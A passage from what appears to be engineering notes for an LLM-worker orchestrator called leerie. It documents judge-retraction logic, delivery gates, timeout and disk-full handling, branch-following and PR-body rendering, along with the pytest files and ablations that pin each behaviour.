Retraction is right under either reading. If the judge refined, retraction
lets it; if it resampled, retraction lets the latest evidenced verdict win and
terminates the deadlock, with the oscillation guard bounding the churn. A set
that cannot drop the current verdict makes the prompt unsatisfiable regardless.
So the fix is retraction (`judge_confirmed.difference_update(spurious)`), not
demoting the judge — 1.6% is far too low to strip terminal authority, though
it is the number to re-measure if the rate climbs.

**Tests, in `tests/test_phase_classification_gate.py`.** Three directional
tests fix the rule from three sides. The retraction row is additionally
covered by the recorded-transcript replay below, which reddens on the same
ablation; the other two are singly covered, so deleting either leaves the
rest green against a wrong rule:

| test | pins | what breaks without it |
|---|---|---|
| `test_evidenced_spurious_retracts_an_earlier_confirmation` | an evidenced objection retracts | the original deadlock returns |
| `test_narrower_later_round_does_not_retract` | OR-accumulation survives the fix | the 2026-07-31 regression returns — a round reviewing a narrower set says nothing about categories it did not look at |
| `test_vague_spurious_does_not_retract` | the anti-gaming converse | a claim too vague to gate would still strip a category |

`test_replays_the_recorded_non_converging_transcript` replays the run's own
judge responses. It deliberately uses multi-sentence evidence prose rather
than a toy string, so the drop-list formatting is exercised on a real payload
shape. Ablation: removing the `difference_update` turns both it and the
retraction test red.

**The converged-gate no-work consumer**, in `tests/test_no_work_judge.py`
(DESIGN §8 *The healthy-path consumer* — measured 2026-09-22:
`likely_already_satisfied` had exactly one reader, the exhaustion arm, so
three consecutive re-runs of an already-merged task each cited the landed
commits, converged, and shipped a PR anyway). Every behavioral test drives
the real `phase_classification_gate` with a `claude_p` stub dispatching on
`schema_key` (so the two judges' stubs cannot mask each other) and asserts
terminal-state VALUES: confirm → routed True + `no_work_required` +
`no_work_confirmation` carrying both evidences verbatim; dispute / crash /
empty-evidence confirm → planning proceeds; flag-unset,
`skip_satisfied_check`, and `skip_classification_check` (the gate never
runs, so the consumer never fires — a documented side effect) → call
count of **zero** for `no_work_judge` (anti-vacuity — an unwired hook
still "returns False"); the judge's user_prompt carries the claim text
and `required_items` (substance, not structure); the consumer resets the
judgment worktree before the spawn (same discipline as the
satisfied-probe sweep, pinned by ordering on the source); and the
exhaustion arm still routes on raw trust with no judge spawn (its
documented boundary, unchanged).

**Two traps this incident re-confirmed.**

*The exhaustion message counted the wrong thing.* It printed
`caps['judgment_check_rounds']` (3) regardless of what ran, while
`_run_checked_loop` fires feedback only while `rnd < max_rounds - 1` — so a
3-round budget re-classifies at most **twice**, and once when the oscillation
guard aborts early. Both counts are pinned
(`test_exhaustion_reports_the_real_reclassify_count`,
`test_exhaustion_count_reflects_an_early_oscillation_abort`). The first draft
of that test read the count off `SystemExit.args` and passed against the
broken message: `die()` writes to **stderr**, so the assertion was checking an
empty string. Read it with `capsys`.

*A guard for a defect class lives where the repo put it, not where the change
is.* `--skip-classification-check` was added in the same change and seeded
only under `if args.resume:` — the `skip_coverage_check` defect verbatim
(`## LEERIE_COMMIT state field` above, which also explains
`test_no_resume_only_state_keys` and `_state_init_branch_keys`). The warning
comment recording that earlier defect sits a few lines above where this one
was omitted, inside the same dict literal — no line count here, because it
moves with every edit to `_run_phases`. It was inert on every fresh run,
which is exactly the case the gate's own exhaustion `die()` tells the operator
to re-run with. `tests/test_state_fields.py::test_no_resume_only_state_keys`
catches it generically and went red; the targeted test selection that
"validated" the change never ran that file.
`test_the_skip_flag_is_actually_seeded_on_a_fresh_run` is the named pin,
importing `_state_init_branch_keys` rather than re-implementing the walk. The
consumer-side test (`test_skip_flag_never_spawns_the_judge`) hand-sets
`st.data`, so it was structurally blind to the producer — the
structure-vs-substance rule again.

**Suppression does not fix a wrong signal, and an instance is not the class.**
`CATEGORY_NO_DIR` was first made to yield to `judge_confirmed` alongside the
two RISK advisories, on the reasoning that its `docs/` heuristic is wrong for
a repo whose documentation deliverable is a root README. Yielding did not
address that: `judge_confirmed` is empty on the initial `phase_classify`, so a
correct classification was still flagged inside that function's own retry
loop, before the judge had run at all. The next attempt added a `README*`
glob — case-sensitive on Linux, so `readme.md` still flagged. Two fixes, both
of which named the class in the commit message and shipped an instance.

Measuring the check instead of reasoning about it inverted the priority.
Across 468 recorded runs (766 classifier calls) `CATEGORY_NO_DIR` fired **27
times in 19 runs, every one of them for `infrastructure` and none for
`documentation`** — on a repo that is a conventional CDK project, `cdk.json`
at the root with stacks under `src/infrastructure/`, a layout the rule matched
neither way. It never changed a classification (the classifier held
`infrastructure` in all 13 runs where it could have folded), but it **gates**
— `CATEGORY_NO_DIR` is absent from `_ADVISORY_ISSUE_LABELS` — so each firing
cost a round: within that one repo, **4.36** mean classifier calls when it
fired against **1.39** when it did not. Controlling within the project matters;
the cross-project figure is confounded, because every firing was in one repo.

The rule is now an evidence predicate (`CATEGORY_EVIDENCE` +
`_category_evidence_found`): directories case-insensitively at the root or one
level down, root marker files by case-folded stem, and root globs. Validated
against the real trees before it was written — `api` satisfied by `cdk.json`,
`leerie` and `barnacle` still unsatisfied, so the 24 false firings go and the
3 genuine ones stay. `test_vendored_match_is_not_evidence` is the anti-vacuity
counterpart to the nested-directory pin: without the `node_modules` skip that
pin would pass for the wrong reason on any npm project.
`test_message_names_every_form_of_evidence` asserts the advisory text against
`CATEGORY_EVIDENCE` rather than a hardcoded sentence — the text is the remedy
a *gating* check hands the classifier, and the old wording named only the
directories, misreporting it on all 27 firings.

General rule: when a check is wrong rather than merely ill-timed, suppressing
it later leaves the first call still wrong — and when a commit message claims
a class, the test must pin the class, or the next round finds the instance you
left.

`tests/test_resolve_skip_classification_check.py` locks the env-var name and
the `leerie.toml` key. Precedence lives in the shared `_resolve_bool_pref`, so
what this file adds is the wiring. Both `test_the_toml_key_is_not_a_sibling_key`
and `test_the_env_var_is_not_a_sibling_var` make the sources *disagree* — a
sibling set `true` while this one is explicitly `false` — because two agreeing
sources cannot distinguish a correct read from a bypass, and leaving this one
merely *unset* would test fall-through to the default rather than a
disagreement.

## Lessons worth keeping

**A handler must survive its own exception, not merely catch it.** `main()`'s
`except DiskLowSpace` arm opened with an unguarded `st.save()`, and
`State.save()`'s own out-of-space conversion is one of the three raise
sites — so on the disk-full path the save re-entered the failure and raised
again *from inside the handler*, escaping `main()` and skipping cleanup, dep
capture, and the `EXIT_LOCKED` assignment. `test_survives_a_save_that_is_still_failing`
in `tests/test_disk_preflight.py` now asserts against *every* save in the
arm; fixing that one arm was not the fix — eight other handlers carried the
identical bare `st.save()` (including `except BaseException`, where a raise
hides the real bug in `__context__`), all now routed through
`_save_state_best_effort` (logs, never raises — read-only run dirs raise
`PermissionError`, measured). The test it replaced asserted only
`issubclass(DiskLowSpace, BaseException)`, a tautology that reasoned to a
false conclusion.

**A timeout is infrastructure, not a leerie bug.** `_invoke` converts
`asyncio.TimeoutError` into `subprocess.TimeoutExpired` — an `Exception` but
**not** a `WorkerError` — so every `_run_checked_loop` caller took its
generic-bug arm and `die()`d instead of retrying, and five bare `except
WorkerError` sites let it escape entirely (the per-worker timeout table made
this ~4x more reachable for the 18 workers whose ceiling it lowered, though
the stated motivation was a hung `classifier`). The retry arm and those five
sites now name `subprocess.TimeoutExpired` alongside `WorkerError`. Never
interpolate one into a message: `str()` on a `TimeoutExpired` renders `cmd`
— the entire `claude -p` argv with an inlined system prompt, the 50 KB
terminal dump `_run_implementer`'s handler documents.
`_brief_worker_exc` names `exc.timeout` instead; `tests/test_checked_loop.py`
pins both the retry and that the argv never reaches a warning line.

**Derivation guards are one-directional unless you write the converse.**
Both `TIMEOUT_DEFAULT_PER_WORKER` tests iterated the *table*, so deleting
five entries passed the whole suite while those workers silently reverted
to the 5400s global; `test_every_measured_worker_below_the_cap_is_IN_the_table`
iterates the measured summary instead. `main()`'s caps wiring had the same
shape: its guard asserted the value line plus `"args.worker_timeout"`, which
appears *on* that line, so deleting the explicitness assignment left it
green.

**Ablate a pattern against its corpus instead of adding alternatives.**
`_host_finalize_is_auth_or_network_push_error` carried 11 alternatives;
removing each in turn showed only three load-bearing for the 9 real git
cases, and four were unreachable false-positive surface behind the
`^(fatal|remote):` anchor. Dropping them kept 9/9 and fixed three hook
misclassifications. `_host_finalize_ssh_transport_failure` was **provably
dead**: its condition was a line the first arm already matched, which ran
first.

## The repeat-run loop closure (2026-09-28)

Six features from one diagnosis (the barnacle repeat-run loop; measured
root causes in DESIGN §5 *Defect-scope audit*, §6 *A fresh run refuses a
stale base*, §8 *A dispute's evidence is planning input* / *The delivery
gate*, §12 L4; this section originally said five — the classifier rule
below shipped without a pin or an inventory entry, caught in review
round 8):

**Classifier standing-constraint extraction**, in
`tests/test_classifier_standing_constraint_prompt.py`: prompt-content
pins on the never-omitted carve-out's load-bearing clauses (the force,
the class definition, the verbatim-extraction instruction) plus a
section-ordering pin that the rule sits inside the Required-items
instructions. A prompt rule with no pin is exactly the
"present one run, absent the next" regression class the rule itself
closes.

**Dispute threading**, in `tests/test_no_work_judge.py` (extended) +
`tests/test_no_work_dispute_ctx.py`: the dispute arm persists both halves
to disk (value-asserted via a direct `state.json` read — a second
`State()` would trip the single-owner flock), and the ctx tests drive the
REAL `phase_plan`, asserting the judge's evidence text lands in the
planner prompt verbatim; falsified live — deleting the injection fails the
delivery test. Crash / confirm / empty-evidence persist nothing.

**Base freshness**, in `tests/test_base_freshness_check.py`: real repos,
real bare origin, real second writer. The load-bearing case is the
measured incident shape — origin advanced, local tracking ref stale and
EQUAL to HEAD, so only the function's own fetch can discover the
staleness; a fetch-less comparison passes it. Plus
fetched-but-not-pulled-then-offline (the stale ref alone must refuse),
ahead/diverged/no-origin/detached silent, and launcher wiring pins
(`IS_RESUME` gate, env hatch, shared truthy vocabulary).

**Operator-overlap tripwire framing**, in
`tests/test_tripwire_operator_signature.py`: predicate truth table
(all-untracked true; tracked / mixed / HEAD / ref / empty false) paired
with behavioral message tests through the real `_assert_repo_unchanged`
under `--stop-on-repo-change` — including that a worker adding a file ON
TOP of a tracked edit is never softened there (the warn-by-default path
classifies each newly-warned batch instead; see below).

**Warn-by-default sentinel**, in `tests/test_repo_change_warn_default.py`:
drives the real `_assert_repo_unchanged` against a real git repo with
`stop_on_repo_change` off — no exit, the WARNING carries the delta and the
operator/escape hint (asserted by value, not by the absence of a raise);
a persisting delta is warned once across repeated checks and a new one
warns alone, but a re-edit of a warned file, or a new file inside a warned
`?? dir/`, re-warns as "changed again" (`_delta_fingerprint`), while
gitignored churn inside a warned directory does not; the fingerprint is
`lstat`-only (a test forbids `open`), resolves C-quoted porcelain names,
and never mistakes an untracked `x -> src.txt` for a rename; a list-form
`repo_change_warned` from an earlier build is adopted on resume without
a crash or a repeat warning; the fingerprint never raises (a non-UTF-8
directory listing, an undecodable porcelain escape, any unexpected
error all give a value); a commit during planning is warned as becoming
part of what the run builds on and pushes, a file edit is not; the
baseline is untouched after a warning (it feeds `_acceptance_own_start` and
`_acceptance_report_base`); with the flag on, a HEAD move dies under the
execute-wave call shape (through the real `_execute_check_porcelain_only`)
that is silent by default, and both die framings name the way to continue
past one's own changes (resume without the flag). Plus
`resolve_stop_on_repo_change` precedence with disagreeing inputs, and
`main()` wiring driven for real up to `_orchestrate` (env alone, flag
alone, neither). The die-asserting tests in `tests/test_work_sentinel.py`
and `tests/test_tripwire_operator_signature.py` set the flag explicitly.
`tests/test_phase_execute_wave_flow.py` drives the real wave loop:
`setup-run.sh` receives the working branch, its fallback warning is
logged, and the per-wave check is porcelain-only exactly when the flag is
off.

**Run follows its working branch**, in `tests/test_working_branch_follow.py`:
real repos and the real `setup-run.sh` / `planning-worktree.sh` — with the
operator switched to another branch mid-run, the run branch and the planning
worktree still land on `refs/heads/<working_branch>` (both red against the
pre-change scripts), paired with partners that must stay green either way: a
pull of the same branch is followed, and no argument / `HEAD` / an unknown
branch falls back to the live HEAD. Plus `_working_branch_arg` and the
wiring at both call sites, and the satisfied-probe cache key:
`_base_tree_sha` must equal the HEAD the real `planning-worktree.sh` leaves
the worktree on (a live-HEAD key, the pre-fix behaviour, fails it after a
branch switch), with the HEAD fallback for no / `HEAD` / unknown branch.
Behavioural partners for what was first pinned only by source: the
switch-then-advance incident driven through two real
`_filter_satisfied_subtasks` sweeps (two probes; a live-HEAD key trusts
the stale verdict and probes once); a vanished recorded branch warns on
stderr in both scripts, `setup-run.sh` still records the requested name,
and `_ensure_planning_worktree` logs the warning while ordinary git stderr
stays quiet; a branch shadowed by a same-named tag (recorded as
`heads/<name>`) is still followed by both scripts and `_base_tree_sha`.
Task-reference staging (`_switched_branch_only_paths`): a deliverable or a
`.claude/` file committed only on the switched-to branch is not staged,
while an untracked report, a `git add`-ed-but-uncommitted document, an
untracked `.claude/` and a file committed on the run's own branch after
the reset all are — and gating is per file, so an untracked spec beside a
switched-branch file under the same glob, and an untracked
`.claude/settings.local.json` beside a switched-branch `.claude/` file,
are still staged. Set tests cover literal matching of `[`-bearing names
and an `ls-tree` failure (only that call fails) giving the empty set; the
`refs/heads/<name>` form is accepted by `_working_branch_ref` and both
scripts. A skipped task-named file is named in a WARNING, and an
undecodable `ls-tree` gives the empty set while staging carries on with
the other references.

**Delivery gate**, in `tests/test_delivery_gate.py`: sample counts are
the observable (1 on a clean first pass, 3 when flagged — a gate that
always or never votes fails the count assertions); majority truth table
(omitted index = met vote, last duplicate wins, garbage indices);
executed recheck for both remedied and residual; a recheck never reports
remedied an item it did not read (DESIGN §8 *Remedied is a verdict the
recheck reached, never an absence*, #613): a confirmed-unmet item no sample
inspected even when re-asked, or whose every unmet vote is worker-only, is
recorded in `unknown_after` with its reason and no "verified remedied" line
is logged; with two confirmed-unmet items, one read met and one unread, the
line says "1 of 2"; a contract-only recheck logs nothing remedied; and
`_judged_unknown_reason`'s table pins the reason per detail. Falsified:
undoing the recheck's classification fails 3 tests. The pre-pass's summary
likewise counts only met verdicts (DESIGN §8 *Verified met is a verdict a
pass reached, never an absence*, #890): an item no sample read, a worker-only
item and an external item are each named NOT verified and no "every required
item verified met" line is logged; a `test_id_diff` item counts met only on
the failing-test-ID diff's met verdict, else is named with that verdict; all met still logs it; and
`test_every_verified_summary_is_pinned` requires each summary text saying
"item(s) verified met"/"item(s) verified remedied" to have a behavioural pin in
`VERIFIED_SUMMARY_PINS`, both directions. Falsified: counting an item met by its
absence from the unmet list fails 3 tests. Both resume sentinels;
the conformer section text (the routed VALUE); `_run_phases` ordering
pins. Falsified live: flattening the majority threshold fails 3 tests.
The finding-level contract verdict (DESIGN §8 *The gate judges the
finding, not only the items*) is covered by executed-gate arms in the
same file: a flagged contract buys the 3-sample vote (count
assertion) and the +12 budget allowance (54 at the harness's two
items, where item-only arithmetic gives 42 — the pinned pair
discriminates; item-only alone reaches 54 at four
items); persistence of
`contract_before`/`contract_after` with the winning sample's evidence
VALUE; the 1-1-1 split failing open to met; a conflict ALONE
persisting both contracts and skipping the recheck, while a
conflict alongside unmet items DOES buy the recheck and a met
verdict there lands in contract_after
(test_pre_pass_conflict_with_unmet_items_rechecks_the_contract);
contract-only-unmet triggering the recheck; the formatter's
DEFECT CONTRACT block carrying the evidence value; and the
EXECUTED COMMANDS RECORD section reaching the
judge's actual payload from a synthetic worker log.
`tests/test_finding_level_gate.py` covers the non-judge halves:
`_executed_commands_digest` (BLT-verb filter, verbatim result tails,
no-result and missing-log arms, entry cap),
`_prior_delivery_residual` (newest same-task run wins; a newer CLEAN
same-task run stops the lookback rather than resurrecting a resolved
residual; contract-unmet and contract-conflict record shapes; no
siblings/empty task), and the cross-run `prior_delivery_residual`
planner-ctx injection driven through the REAL `phase_plan`
(evidence text reaches the planner prompt verbatim; the common
no-residual case carries no key), plus the planner-prompt
documentation pin. Round-1 review arms in the same files: the
recheck call-site pin (`test_recheck_spawns_on_either_flagged_half`
— the contract-only case's recheck was dead when the call site
gated on the items list alone); the `timeout`/env-prefixed digest
arms (a dropped prefix turned a real execution into a confident
false unmet); and a recheck met-verdict superseding a pre-pass
conflict. Round-2 arms: the crashed-newer-run SKIP keyed on
orchestrator.exit_code — the decisive shape is the die() crash,
which WRITES finished_at (a discovery sentinel, not completion)
plus a nonzero exit code, so a finished_at-keyed filter was
falsified against live telemetry, and a rerun-after-crash must not
hide the last completed residual; digest failure degrading to
items-only judging (the real prejudge runs, the record section is
absent, and without the degrade guard the raised error would
escape — the crash-or-not outcome is the discriminator); the
contract-only formatter header claiming no unmet items while the
with-items header still does; and a conflict DISCOVERED at the
recheck landing in contract_after with both contracts. The
paid-but-empty audit's log line is pinned in
`tests/test_defect_scope_audit.py` (executed phase, capsys).
The judge's item-scaled turn budget (`min(30 + 6*items, 90)`,
DESIGN §8 *The judge's turn budget scales with the item count*) is
pinned by a parametrized consumer-executing test asserting the
`max_turns` value `claude_p` RECEIVES for disagreeing item counts —
1→36, 9→84 (the measured incident's larger list), 11→90 (the first
clamped count), 20→90 — so a hardcoded bypass fails multiple params.

**Ground-truth availability and the `unverifiable` verdict (S-4,
DESIGN §5 *Report-named ground truth* / §8's unverifiable rule).**
In `tests/test_delivery_gate.py`, executed through the real
prejudge against the real filesystem: the load-bearing downgrade
arm (a judge claiming met while the audit is data-dependent and
every named input is absent persists as `unverifiable` with
`judge_claimed: "met"` and both evidence halves, at one sample —
the exact silent shape two consecutive live v0.33.0 gates
shipped); its converse (all inputs present → met stands, no
availability section); the partial case (per-input PRESENT/ABSENT
lines in the payload, no downgrade — each of the three availability
fixtures' audit-time `present` flags deliberately DISAGREES with the
filesystem, so a gate trusting the stale record fails);
`unverifiable` as a first-class 2-of-3 tally verdict with the last
winning sample's evidence; `unverifiable` never buying the
recheck (`_delivery_recheck_due` False, zero samples spent); the
VOTED-path downgrade (round-1 falsification gap: deleting that
call left the suite green because every availability fixture
exited through the 1-sample early return — the arm forces the vote
with a 1-of-3 item flag while all three samples claim met over an
all-absent ground truth, and asserts the downgrade's verdict at
three calls); and the two voted-unverifiable log arms (no ground_truth, and
absent-inputs-on-a-NOT-data-dependent audit — round 2's corner:
the operator line states the judge's evidence and asserts the
ABSENCE of the --inspect-dir remediation and the data-absence
narrative, which the orchestrator's own record never established;
the second arm's payload still lists the absent input factually). In
`tests/test_finding_level_gate.py`: the `contract_unverifiable`
residual carrying exactly the sibling audit's absent paths in
`missing_inputs` (the present one excluded), and a recheck met
superseding a pre-pass unverifiable (same after-outranks-before
rule as conflict).

**Ground-truth resolution and the repro-decides duty (S-5, DESIGN
§5 *Resolution is the auditor's judgment* / §8's present-inputs
paragraph).** In `tests/test_delivery_gate.py`, executed through
the real prejudge: the load-bearing resolution arm reproduces the
live incident's exact shape — verbatim path absent,
auditor-resolved mount EXISTS → presence comes from the
resolution, the downgrade does NOT fire, and the payload names
"PRESENT at <resolved>"; all-present WITH a repro emits the
converse-duty section naming the repro — presence at the shown
locations only, never executability (met stands);
all-present WITHOUT a repro stays silent. In
`tests/test_defect_scope_audit.py`: the four-way resolution truth
table against the real filesystem (container view; host view with
the winning probe recorded; dangling resolution kept on the record
for the gate's re-probe; null), the phase persisting
`resolved_path`/`repro_command`, and three documentation pins
(auditor: resolution is a verified claim, never a guess; planner:
the acceptance-subtask directive; judge: the repro-decides rule).
Round-1 arms in `tests/test_finding_level_gate.py`: the digest's
repro-verb widening on the measured failure shape (a node-led
repro on a pnpm-verbed repo is EXCLUDED without `repro_command`
and included with it — the two calls disagree, so a widening that
ignores the parameter fails) and `_repro_verbs`' lead-strip/
multi-segment/garbage truth table. The availability-sentence pin
asserting the ABSENCE of the retired "executable against them"
claim (the orchestrator states presence, never unverified
executability) lives in `tests/test_delivery_gate.py`, inside the
all-present-with-repro arm. Round 4's hardening pin
(`tests/test_defect_scope_audit.py`): the `ground_truth` REQUIRED
lists are value-asserted — `resolved_path` and `repro_command` are
attestations the gate depends on and must not be skippable by
omission (the `change_shape` precedent; null stays the honest
unfound/no-repro answer).

In `tests/test_defect_scope_audit.py`, executed
through the real phase: the one-shot empty-enumeration re-ask
(recovered sites become the scope, exactly two calls, the
corrective prompt carries the previous answer; a re-ask crash
keeps the empty answer at two calls; a flip to not-applicable is
honored; non-empty sites never re-ask), `_check_ground_truth_inputs`
(per-input filesystem truth with `~` expansion — the two inputs'
answers disagree, so a hardcoded bypass fails; malformed shapes
tolerated), and the persisted `ground_truth` plus the loud
`--inspect-dir` remediation log (capsys, path value asserted).
The HEAD-probe/pre-schedule cap asymmetry is pinned from both sides:
40 on the executed helper in
`tests/test_mid_run_satisfied_no_commits.py`, 20 on the executed
filter in `tests/test_probe_typed_reason.py`.

**Defect-scope audit**, in `tests/test_defect_scope_audit.py`: the phase
executed for the bug-fixing / not-applicable / crash / malformed-site
arms; ctx delivery through the real `phase_plan` asserting the BYPASS
site's symbol reaches the planner (the historically-missed role); the
mechanical floor's file-set normalization (dot-prefix) and
silent-when-inapplicable arms.

**Defect-scope trigger calibration (unconfirmed-cause reports)**: the
evidence base is live telemetry plus a host bench, not a pytest file —
the prompt change is advisory surface with no new code path to pin. On
the audit's first two live runs (one task, 2026-09-28) the auditor
declined with reasoned multi-turn rationales (8 and 11 turns), each
reasoning inside the stock prompt's not-applicable carve-out. A
six-arm host elimination ladder (same tree, same report, verbatim
live `user_content`) accepted on all 13 control replicates across
every component of the live worker path — free-form (3),
`--json-schema` (2), exact live framing (2), `sonnet[1m]` (2), the
real `_StrictOutputProxy` driven standalone (2), and a
container-equivalent arm (image CLI version, credentials-only config,
full worker argv) (2) — so no single component drives the decline
(the best-fit shared rate makes the observed split's joint likelihood
≈0.3%; an exact placement test — both declines landing in the 2 live
slots of 15 trials, 1/C(15,2) — gives ≈1%; either way the split is
not sampling noise). The calibrated prompt
forecloses the carve-out reasoning by name; its one host replicate
enumerated candidate-mechanism sites on the same input, but is
NON-discriminating (the stock control also accepts on the host), so
the calibration's real test is live. That live confirmation lever is
the next run's `state.data["defect_scope"]`: `applicable: true` with
sites confirms; two more declines falsify the calibration. Guard
rails that do run in pytest: the foreign-identifier scan over both
edited prompts (`tests/test_prompts_have_no_foreign_identifiers.py`)
and the existing `tests/test_defect_scope_audit.py` arms —
prompt-agnostic except `test_planner_prompt_documents_the_key`,
which pins the `defect_scope`/`chokepoint` mentions in the planner
prompt.

## Self-reported risk routing (2026-10-01)

One diagnosis (the phoenix GDPR-deletion run, leerie v0.32.2: a planner
criterion quoting an external API's message wording propagated through an
honest-but-unconsumed implementer disclosure into shipped brittle code;
DESIGN §9 *Self-reported risk is routed, not read* and *The success
criteria are not the ceiling of this attack*), five surfaces:

**The routing helpers**, in `tests/test_risk_register.py`: the incident
pin (an `exercised: false` + valid `unexercisable_reason` result — the
exact shape `check_production_evidence` passes silently — must land in
`_collect_subtask_risks` with the reason text asserted by VALUE); the
two-tier union and malformed-entry drops; the fail-safe disposition
union (conformer silence, `accepted`, `confirmed_defect` — never
addressed by design, its act gates instead — an unrecognised or
non-string item, and a `mitigated` with neither a `fixed: true` defect
entry nor a `kind: "tests"` `file_updates` entry each leave the risk
unaddressed — inputs disagree per case); positional mapping pinned
against `_format_self_reported_risks`'s own item order; schema
substance (the implementer enum really rejects an unknown kind); the
rollback neutralization (`conformer_repair_rolled_back` present with
both repair records → not addressed); the renderer's
work-not-in-the-PR filters (a `blocked` sid skipped; an
`accepted_blocked` sid skipped despite its rewritten `complete`
status; malformed status/registry values degrade instead of raising);
and the EXECUTED settle path (`test_settle_success_path_populates_and_pops_the_register`
drives the real `_settle_subtask` — mutation-
probed: dropping the `impl_res` threading, the register write, or the
pop each kills it — plus the confirmed-without-filing advisory
warning).

**Conformer threading**, in `tests/test_run_conformance_phase.py`:
behavioral probes that execute both consumers — `_run_conformance_phase`
threads the challenge text (detail values, not a key) into the
`_run_conformer` call, a risk-free result threads `None`, and the real
`_run_conformer` renders a given block into the worker's user prompt.
The same file carries the producer-side survival pins for
`conformer_repair_rolled_back`, one per flag-setting arm (seven
assignment sites) plus the evasion shapes: protected-path rollback
(`test_protected_path_rollback_neutralizes_repair_records`),
strict-clobber rollback
(`test_strict_clobber_rollback_neutralizes_repair_records`), the
honesty-validator rejection
(`test_malformed_result_neutralizes_repair_records`), the
committed-by-this-pass rule
(`test_zero_commit_pass_citing_committed_path_is_neutralized` — a
cited path absent from the phase's own diff;
`test_zero_commit_fixed_claim_is_neutralized` — fixed:true with zero
phase commits; and the positive control
`test_committed_cited_repair_is_not_neutralized`, proving a real
committed repair still clears), a reported deleted test — a valid update,
never malformed, but no repair
(`test_a_round_that_deletes_a_test_file_it_reports_is_not_malformed`,
#1044; its validator, final-pass and shipping-tree re-decision
counterparts are in `tests/test_validate_conformance_result.py`,
`tests/test_run_final_conformance.py` and
`tests/test_final_defects_of_the_shipping_tree.py`), and the clean-tree gate (I1, DESIGN
§8 *A worker leaves its tree clean*): a round left dirty past its re-asks
is rolled back and neutralized
(`test_conformer_left_dirty_is_rolled_back_and_recorded`), one committed
on the re-ask keeps its repair
(`test_conformer_reasked_commits_and_its_repair_counts`), and the cited
path is canonicalized before it meets the phase's diff
(`test_noncanonical_spelling_of_a_committed_repair_counts`). The I1 gate
replaced the uncommitted-tests-path check that parsed `-z -uall`
porcelain; its pins (the porcelain-evasion, directory-citation,
rename-origin and sibling cases, 15 collected cases) were deleted with it,
since a tree the gate passed has no uncommitted path to cite, and its
canonicalization pin was rewritten onto the phase-diff match. The gate itself, at every
worker site, is pinned in `tests/test_clean_tree_gate.py` and beside the
implementer, conformer and final-conformer harnesses.

**The PR composition renderers** (two live paths plus `compose_pr_body`,
the never-invoked canonical reference the bash fallback mirrors):
`tests/test_compose_pr_body.py` (reference renders details verbatim;
empty register renders no heading),
`tests/test_pr_writer_git_helper_bounded.py` (the LLM path appends the
section to the accepted body BEFORE the run.json write, appends nothing
on an empty register, and owns the `_strip_worker_risk_sections`
guarantees: a worker-emitted section stripped even with an empty
register, a mid-body copy removed span-limited with trailing sections
surviving, a fence-quoted heading left alone — with fence state
tracked per fence line, so an inline ``` in prose does not flip it and
`~~~` fences are honored
(`test_strip_fence_detection_survives_inline_backticks_and_tildes`) —
the section END equally fence-aware so a fenced `## ` line inside the
section is not a boundary (`test_strip_section_end_is_fence_aware`),
and the U+FE0F variation-selector heading still matched), and
`tests/test_host_finalize_sh.py` (the bash fallback appends run.json's
`pr_end_state` as-is and never re-renders state itself — the jq mirror of
the retired risk dump is gone, so there is no second renderer to drift).

**The PR's end-state section** (DESIGN §6 *The PR's end-state section is
rendered by code, from typed state*), in `tests/test_pr_end_state.py`: the
renderer executed on a state carrying every source, asserting each rendered
line and the order of the six headings; integration content loss under its
own heading, not as a worker risk; caps on the advisory lists; entry text
that cannot open a heading; malformed state rendering nothing; and the strip
of a worker-emitted copy of every code-owned heading, whole-line anchored.
`tests/test_finalize_execution.py::test_phase_finalize_writes_the_end_state_after_the_outcome`
pins that `pr_end_state` is rendered after `_decide_outcome`.

**The PR closes the issues its task says it fixes** (DESIGN §6;
enricai/leerie#759: every PR of a batch whose task said "fix the issue
reported in …#933" left the issue open on merge), in
`tests/test_pr_fixes_issues.py`: the real `phase_classify` (only `claude_p`
stubbed) keeps the classifier's `fixes_issues` entries whose reference is the
task's own and drops one absent from the task, a number that is not one of the
reference's digit runs (`#71` typed as 1), a repository the reference does not
name, one it names only as the prefix of a longer name (`enricai/widgets` in
`enricai/widgets-x#5`), a malformed repository and a duplicate; the end-state section then ends
with exactly one `Fixes …` line per kept issue, and the cited issue is absent.
A task naming none renders nothing; the closing section follows
`## Unconverged`; `compose_pr_body` (the fallback) carries it; a
worker-written copy of the heading is stripped; the classifier schema takes
the field without requiring it. All fail on the parent commit; with the
section's append removed 3 fail; with the quote check removed, the number
matched as a substring, the repository not tied to the reference, or the
repository matched as a substring, 1 fails each.

**What the base already had is stated from the run's records** (DESIGN §6;
enricai/leerie#1084: a `done` run whose feature subtask was dropped as
already met on the base, every item read `met` on the tree that ships,
opened a PR saying the task's main request "is not implemented here"), in
`tests/test_pr_already_on_base.py` (7 tests): the end-state section lists,
under `## Already on the base`, each `already_satisfied`,
`equivalent_coverage` and `satisfied_on_base` drop by title, id and evidence
(the id alone when a record kept no title), and no `satisfied_by_sibling` or
off-tree drop; a run with none renders no section; `compose_pr_body` (the
fallback) carries it; a worker-written copy of the heading is stripped. The
real `_compose_pr_via_llm`, on a real run repository with only `claude_p`
stubbed, hands the `pr_writer` every required item's final verdict and
whether it was read on the tree that ships (an item re-checked on an earlier
tree reads `false`) and the `already_on_base` entries, and the body it
writes holds the code's section once whatever the worker wrote. The real
`_filter_satisfied_subtasks` keeps the dropped subtask's title, and
`tests/test_no_op_base_carries.py::test_passing_verify_and_satisfied_probe_settle_complete_and_dependents_run`
pins the same for a `satisfied_on_base` settle. With the section's append,
both payload fields and both titles removed, 5 of the 7 fail (the
no-section control and the heading strip pass) and the no-op test fails.

**The PR body always fits the forge, and nothing is lost to the fit** (DESIGN
§6; enricai/leerie#796: a long unconverged run pushed its branch and ended
with no PR, `Body is too long (maximum is 65536 characters)`, after four
retries of that same rejection), in `tests/test_pr_body_fits_forge.py`: the
real `host_finalize` with stub `gh`/`git`. A body past 65,536 characters
(two-byte characters, so codepoints not bytes) is sent at or under the limit,
as the composed text's leading whole lines (one more would not fit), the
cut note with its exact counts and run id, and the `pr_closing` lines last
and once; `pr-body.md` holds the composed text exactly. A body that fits is
sent as composed with its final newline and a stale `pr-body.md` is removed;
with no closing the note ends the body. A `GraphQL: Body is too long`
rejection calls `gh pr create` once; the indexing race and a network failure
still make five attempts. A refresh of a cut PR swaps the end state in the
whole text (sent whole when it now fits, `pr-body.md` removed; cut again
when not); a failed `gh pr edit` leaves `pr-body.md` as the PR holds it and
the next finalize swaps once. `_format_pr_closing_section` is the end
state's own last section; `phase_finalize` and `_redecide_finished_run`
record it as `pr_closing`. 11 of the 13 fail on the parent commit (the race
and network cases pass there: unchanged behaviour); undoing the cut fails 4,
the create piping its body past the fitter 2, the retry stop 1, the
